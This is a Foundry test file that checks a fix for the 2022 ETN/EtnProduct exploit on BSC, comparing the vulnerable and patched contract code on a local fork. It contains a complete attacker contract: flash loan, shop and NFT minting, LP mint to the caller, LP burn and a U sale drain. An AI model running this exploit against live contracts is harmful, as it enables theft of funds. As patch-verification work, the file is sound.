// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the ETN / EtnProduct exploit (BSC, Aug 2022).
//
// The fix (patch/fix.diff): EtnProduct.addLiquidity() mints the bootstrap LP to `owner`
// instead of `msg.sender` (the commented-out `// owner,` above the old line was the
// intended recipient). The patched runtime in patch/runtime/<address>.hex is the patched
// source (patch/src/EtnProduct.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-08-EtnProduct_exp --match-path test/EtnProduct_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPairLike {
    function transfer(address, uint256) external returns (bool);
    function burn(address) external returns (uint256, uint256);
    function balanceOf(address) external view returns (uint256);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IRouterLike {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IEtnShopLike {
    function invite(address to, uint256 commId) external;
    function mint(uint256 commId, string memory name, string memory logo) external returns (uint256);
}

interface IEtnNftLike {
    function mintETN(string memory uri, string memory name, string memory cid) external payable;
}

interface IEtnProductLike {
    function newProduct(uint256 commId, uint256 shopId, uint256 price, string memory name, string memory video)
        external;
    function owner() external view returns (address);
    function ownerMap(address) external view returns (address);
    function tokenList(uint256) external view returns (address);
    function totalSupply() external view returns (uint256);
}

interface IUMarketLike {
    function saleU(uint256 amount) external;
}

interface IDVMLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

IERC20Like constant WBNB = IERC20Like(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
IERC20Like constant BUSDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant U = IERC20Like(0xaa33085e8Fa2CB903157324603E4601299E5dA06);
IPairLike constant PAIR = IPairLike(0xc9053B00720EB661BBdDC7BD6abA1d222aAd5a71); // U / product-token pair
IEtnShopLike constant SHOP = IEtnShopLike(0xBceF2955C8955342E9CC92A090bDaEcFF8c562F8);
IEtnNftLike constant NFT = IEtnNftLike(0x48835A9065AF7315916ADfc1f952b7aBebdBFd62);
IEtnProductLike constant ETN_PRODUCT = IEtnProductLike(0x1292267f726e6F313972ec4e14578735473e1649);
IUMarketLike constant MARKET = IUMarketLike(0xc0e8D30D2ead2C324b3f1A8386992Ba1Be534CbF);
address constant DODO = 0x52D1C9E81D2bacDAe4c0E6815E63Db8EFBA5fD37;
IRouterLike constant ROUTER = IRouterLike(0x10ED43C718714eb63d5aA57B78B54704E256024E);

uint256 constant MINT_VALUE = 24.15458972 ether;
address constant ETN_OWNER = 0xa3601967B0c3180b7C2631638dea69eafA956475; // EtnProduct.owner() at the fork block

/// The DeFiHackLabs attack from test/EtnProduct_exp.sol, moved into its own contract so it
/// can run against both versions (same calls, same amounts).
contract EtnAttacker {
    function run() external payable {
        IDVMLike(DODO).flashLoan(0, 9400 * 1e18, address(this), "0x123");
    }

    function DVMFlashLoanCall(address, uint256, uint256 c, bytes memory) external {
        WBNB.approve(address(SHOP), type(uint256).max);
        WBNB.approve(address(NFT), type(uint256).max);
        BUSDT.approve(address(SHOP), type(uint256).max);
        BUSDT.approve(address(NFT), type(uint256).max);

        BUSDT.approve(address(ROUTER), 7380 ether);
        address[] memory path = new address[](2);
        path[0] = address(BUSDT);
        path[1] = address(WBNB);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(7380 ether, 0, path, address(this), block.timestamp);

        NFT.mintETN{value: MINT_VALUE}("fw", "sb", "jb");
        SHOP.invite(address(this), 11);
        SHOP.mint(11, "fw", "sb");

        ETN_PRODUCT.newProduct(11, 0, 10_000_000_000, "jb", "sb");

        PAIR.transfer(address(PAIR), 600_000 ether);
        PAIR.burn(address(this));

        U.approve(address(MARKET), 9_999_999 ether);
        MARKET.saleU(11_253_734_856_316_884_358_000);

        BUSDT.transfer(msg.sender, c);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract EtnProductPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1292267f726e6f313972ec4e14578735473e1649.hex";
    uint256 constant SEED_U = 700_000 ether; // EtnProduct.swapAmount

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 20_147_974);
        vm.label(address(ETN_PRODUCT), "EtnProduct");
        vm.label(address(PAIR), "U/Product pair");
        _restorePreAttackState();
    }

    /// anvil_state.json was dumped from the attack recording and is not a faithful copy of
    /// the pre-attack chain in two places (the original test/EtnProduct_exp.sol fails on it
    /// with "Create2: Failed on deploy"):
    ///  - the product token and the U/product pair that the attack CREATE2-deploys are
    ///    stored with code 0x00, so the deploys collide. On chain both were empty.
    ///  - EtnProduct's slot 0 (`owner`) was never read by the attack, so it is missing (0).
    ///    The vulnerable path never reads it; the patched one does. On chain it held
    ///    0xa3601967b0c3180b7c2631638dea69eafa956475 (eth_getStorageAt slot 0 at block 20,147,974).
    function _restorePreAttackState() internal {
        vm.etch(0x7Af54AC0b056FbF6418DfFc7E26785fdA5Ae2BD3, ""); // product token
        vm.etch(address(PAIR), "");
        vm.store(address(ETN_PRODUCT), bytes32(uint256(0)), bytes32(uint256(uint160(ETN_OWNER))));
    }

    function _applyPatch() internal {
        vm.etch(address(ETN_PRODUCT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attacker drains EtnProduct's U seed and nets ~3,074.53 BUSDT.
    function test_vulnerable_exploitDrainsProtocolU() public {
        uint256 uBefore = U.balanceOf(address(ETN_PRODUCT));
        EtnAttacker attacker = new EtnAttacker();
        vm.deal(address(this), MINT_VALUE);
        attacker.run{value: MINT_VALUE}();

        uint256 profit = BUSDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker BUSDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: EtnProduct U spent", uBefore - U.balanceOf(address(ETN_PRODUCT)), 18);
        emit log_named_decimal_uint("vulnerable: attacker U left over", U.balanceOf(address(attacker)), 18);
        assertEq(profit, 3_074_534_856_316_884_358_000, "attacker nets ~3,074.53 BUSDT");
        assertEq(uBefore - U.balanceOf(address(ETN_PRODUCT)), SEED_U, "protocol seeded 700k U");
        assertGt(U.balanceOf(address(attacker)), 590_000 ether, "attacker walks off with the protocol's U");
    }

    /// Patched: the same attack reverts at the LP burn step; nothing leaves EtnProduct.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 uBefore = U.balanceOf(address(ETN_PRODUCT));
        EtnAttacker attacker = new EtnAttacker();
        vm.deal(address(this), MINT_VALUE);

        vm.expectRevert(bytes("ds-math-sub-underflow"));
        attacker.run{value: MINT_VALUE}();

        emit log_named_decimal_uint("patched: EtnProduct U after", U.balanceOf(address(ETN_PRODUCT)), 18);
        assertEq(U.balanceOf(address(ETN_PRODUCT)), uBefore, "EtnProduct keeps its U");
        assertEq(U.balanceOf(address(attacker)), 0, "attacker gets no U");
        assertEq(BUSDT.balanceOf(address(attacker)), 0, "attacker gets no BUSDT");
    }

    /// Patched: an honest shop owner can still list a product. The pool is seeded as before,
    /// but the LP (the claim on the protocol's 700k U) goes to the EtnProduct owner, who can redeem it.
    function test_patched_newProductSeedsPoolOwnedByProtocol() public {
        _applyPatch();
        address lister = makeAddr("lister");
        address protocolOwner = ETN_PRODUCT.owner();
        assertEq(protocolOwner, ETN_OWNER, "owner set");

        // The lister obtains the shop role the normal way: community NFT 11, invite, shop NFT 1100.
        vm.deal(lister, MINT_VALUE);
        deal(address(BUSDT), lister, 2_000 ether);
        vm.startPrank(lister);
        BUSDT.approve(address(SHOP), type(uint256).max);
        NFT.mintETN{value: MINT_VALUE}("fw", "sb", "jb");
        SHOP.invite(lister, 11);
        SHOP.mint(11, "fw", "sb");

        uint256 uBefore = U.balanceOf(address(ETN_PRODUCT));
        uint256 productsBefore = ETN_PRODUCT.totalSupply();
        ETN_PRODUCT.newProduct(11, 0, 10_000_000_000, "jb", "sb");
        vm.stopPrank();

        address product = ETN_PRODUCT.tokenList(productsBefore);
        assertEq(ETN_PRODUCT.totalSupply(), productsBefore + 1, "product listed");
        assertEq(ETN_PRODUCT.ownerMap(product), lister, "lister owns the product entry");
        assertEq(uBefore - U.balanceOf(address(ETN_PRODUCT)), SEED_U, "pool seeded with 700k U");

        uint256 ownerLp = PAIR.balanceOf(protocolOwner); // the pair is created by this newProduct() call
        emit log_named_decimal_uint("patched: LP minted to EtnProduct owner", ownerLp, 18);
        assertGt(ownerLp, 0, "LP minted to the protocol owner");
        assertEq(PAIR.balanceOf(lister), 0, "lister gets no LP");

        // The protocol keeps the claim: the owner can redeem the seeded U.
        uint256 ownerUBefore = U.balanceOf(protocolOwner);
        vm.startPrank(protocolOwner);
        PAIR.transfer(address(PAIR), ownerLp);
        PAIR.burn(protocolOwner);
        vm.stopPrank();
        uint256 redeemed = U.balanceOf(protocolOwner) - ownerUBefore;
        emit log_named_decimal_uint("patched: U redeemed by owner", redeemed, 18);
        assertGt(redeemed, 600_000 ether, "owner can reclaim the protocol's U");
    }
}
